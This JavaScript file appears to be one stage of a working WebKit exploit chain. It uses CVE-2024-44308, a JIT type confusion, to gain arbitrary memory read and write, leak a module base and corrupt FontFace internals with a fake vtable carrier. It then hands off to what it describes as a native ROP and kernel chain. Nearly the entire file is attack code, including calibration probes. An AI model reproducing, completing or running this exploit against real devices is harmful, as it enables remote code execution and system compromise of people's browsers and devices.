// Deterministic WebProcess entry via CVE-2024-44308 (DFG register-spill type
// confusion). Replaces the probabilistic fd-table RACE: it builds the SAME
// `boot_native_stage` handoff the race produced, so the entire native/ROP/
// GPU-DMA kernel chain runs unchanged.
//
// Flag-gated by `window.USE_CVE_ENTRY` (default OFF -> the proven race path is
// untouched). Requires `cve_primitive.js` loaded first, which exposes the
// faithful, uncaged, fully-arbitrary primitives on globalThis:
//   cve_addrof(obj)->BigInt, cve_read64(addr)->BigInt, cve_write64(addr,val), cve_ready
//
// Reuses globals from arw.js/boot.js/impl.js: winner_view, target, family_name,
// font_sets, impl, is_heap_pointer, is_module_base, boot_native_stage, beacon, verdict.
//
// === ON-CONSOLE CALIBRATION (the only unknowns; everything else is verified) ===
//  - CVE_JSFONTFACE_IMPL_OFF / CVE_FONTFACE_PROPS_OFF: FontFace layout offsets
//    (FontFaceOffsets sprx RE; confirm on-console via addrof(target)+scan below).
//  - The trigger groom warm-up in cve_primitive.js: slot alignment depends on the
//    WebProcess JIT/heap layout, so it needs on-target tuning (deterministic once set).

//#region offsets (verified vs TBD)
const CVE_AB_VECTOR_OFF = 0x10n; // VERIFIED on jsc: TypedArray m_vector field offset
// JSFontFace m_wrapped (+0x18) -> WebCore::FontFace* (font_top). weak_face is the
// CSSFontFace::Client sub-object at font_top+0x20, where [weak_face] == module + wk_client_ap.
// The CSSFontFace property pointer (CSSFontFace+0x08) is filled by configure_map_face in
// boot_native_stage, not written here. Offsets: FontFaceOffsets sprx RE, HIGH confidence.
let CVE_JSFONTFACE_IMPL_OFF = 0x18n;
const CVE_FONTFACE_CLIENT_SUB = 0x20n; // FontFace_top -> CSSFontFace::Client sub-object
//#endregion

// Native data address of a TypedArray's backing store (uncaged absolute pointer).
function cve_ab_backing(view) {
  return cve_read64(cve_addrof(view) + CVE_AB_VECTOR_OFF);
}

// One-shot on-console probe to pin the two FontFace offsets when they are unknown:
// scans the JS wrapper for a WebKit-heap pointer (the impl) and reports it so the
// operator can set CVE_JSFONTFACE_IMPL_OFF, then module == read64(impl)-wk_client_ap.
function cve_probe_fontface(face) {
  const base = cve_addrof(face);
  const hits = [];
  for (let off = 0x08n; off <= 0x40n; off += 0x08n) {
    const v = cve_read64(base + off);
    // report any WebKit-heap pointer whose target looks like the FontFace primary vtable
    if (v >= 0x1000000000n && v <= 0x1002000000n && (v & 0x7n) === 0n) hits.push({ off: '0x' + off.toString(16), font_top: '0x' + v.toString(16) });
  }
  beacon('CVE_FFPROBE', 'jsFace=0x' + base.toString(16) + '|impl_candidates=' + JSON.stringify(hits));
  return hits;
}

async function cve_build_handoff() {
  if (!globalThis.cve_ready) throw new Error('CVE_PRIMITIVE_NOT_READY');

  // (b) controlled carrier at a known WebProcess address == the race's winner_view@backing.
  const car = new Uint8Array(256);
  const backing = cve_ab_backing(car);
  if (!is_heap_pointer(Number(backing))) throw new Error('CVE_BACKING|0x' + backing.toString(16));
  winner_view = car; // consumed by pack_callback_graph / configure_map_face (native byte writes)

  // (c) a real FontFace whose sizeAdjust setter fires the fake consumer vtable.
  const nonce = ((Date.now() ^ ((Math.random() * 0x7fffffff) | 0)) >>> 0).toString(16);
  target = new FontFace('p1242_' + nonce, 'local(Helvetica)', { unicodeRange: 'U+0041' });
  family_name = target.family;

  const js_ff = cve_addrof(target);
  cve_probe_fontface(target); // emit the live impl-offset beacon for on-console confirmation

  const font_top = cve_read64(js_ff + CVE_JSFONTFACE_IMPL_OFF); // m_wrapped -> WebCore::FontFace*
  if (font_top < 0x1000000000n || font_top > 0x1002000000n || (font_top & 0x7n) !== 0n)
    throw new Error('CVE_FONTTOP|0x' + font_top.toString(16));
  const weak_face = font_top + CVE_FONTFACE_CLIENT_SUB; // CSSFontFace::Client sub-object

  const module = cve_read64(weak_face) - BigInt(impl.wk_client_ap);
  if (!is_module_base(Number(module))) throw new Error('CVE_MODULE|0x' + module.toString(16));

  const loaded_promise = backing;
  // Point m_backing (weak_face+0x10 = font_top+0x30) at our carrier, so the carrier
  // becomes the fake CSSFontFace; its property pointer (carrier+0x08) is then filled by
  // boot_native_stage's configure_map_face(packed_properties). m_loadedPromise (weak_face+0x18)
  // is set for read_client_module's integrity read.
  cve_write64(weak_face + 0x10n, backing);
  cve_write64(weak_face + 0x18n, loaded_promise);
  const packed_properties = backing + 0xa0n; // carrier offset for the fake properties (on-console-calibratable)

  const properties_context = document.createElement('canvas').getContext('2d');
  font_sets = [new FontFaceSet([]), new FontFaceSet([]), new FontFaceSet([])]; // boot uses font_sets[1]

  beacon(
    'CVE_HANDOFF',
    'backing=0x' + backing.toString(16) + '|weak_face=0x' + weak_face.toString(16) + '|module=0x' + module.toString(16),
  );

  return {
    backing: Number(backing),
    weak_face: Number(weak_face),
    loaded_promise: Number(loaded_promise),
    packed_properties: Number(packed_properties),
    family_name: family_name,
    properties_context: properties_context,
  };
}

async function cve_arw_main() {
  // JIT capability probe: CVE-2024-44308 is a DFG JIT bug; if the User's Guide WebView
  // runs JIT-off (likely), no DFG bug can ever fire and the race is the only viable class.
  try {
    var _wasmType = typeof WebAssembly;
    var _wasmInst = 'n/a';
    if (_wasmType === 'object') {
      // minimal valid empty wasm module; instantiation needs the JIT compiler
      var _bytes = new Uint8Array([0,97,115,109,1,0,0,0]);
      try { var _m = new WebAssembly.Module(_bytes); new WebAssembly.Instance(_m); _wasmInst = 'ok'; }
      catch (we) { _wasmInst = 'FAIL:' + String((we && we.name) || we); }
    }
    beacon('CVE_JIT', 'wasm=' + _wasmType + '|wasmInstance=' + _wasmInst);
  } catch (e) { beacon('CVE_JIT', 'probe-err=' + String((e && e.message) || e)); }
  var _ao = 'n/a';
  try { if (globalThis.cve_ready) { _ao = '0x' + cve_addrof({}).toString(16); } } catch (e) { _ao = 'ao-err'; }
  beacon('CVE_ENTRY', 'ready=' + (globalThis.cve_ready ? 1 : 0) + '|' + (globalThis.cve_calib || 'no-calib') + '|ao=' + _ao);
  try {
    const handoff = await cve_build_handoff();
    await boot_native_stage(handoff);
    return { ok: true, verdict: 'CVE_OK' };
  } catch (e) {
    const msg = String((e && e.message) || e).slice(0, 120);
    if (typeof verdict === 'function') verdict('CVE_ENTRY|' + msg, 'fail');
    return { ok: false, verdict: msg };
  }
}

globalThis.cve_arw_main = cve_arw_main;
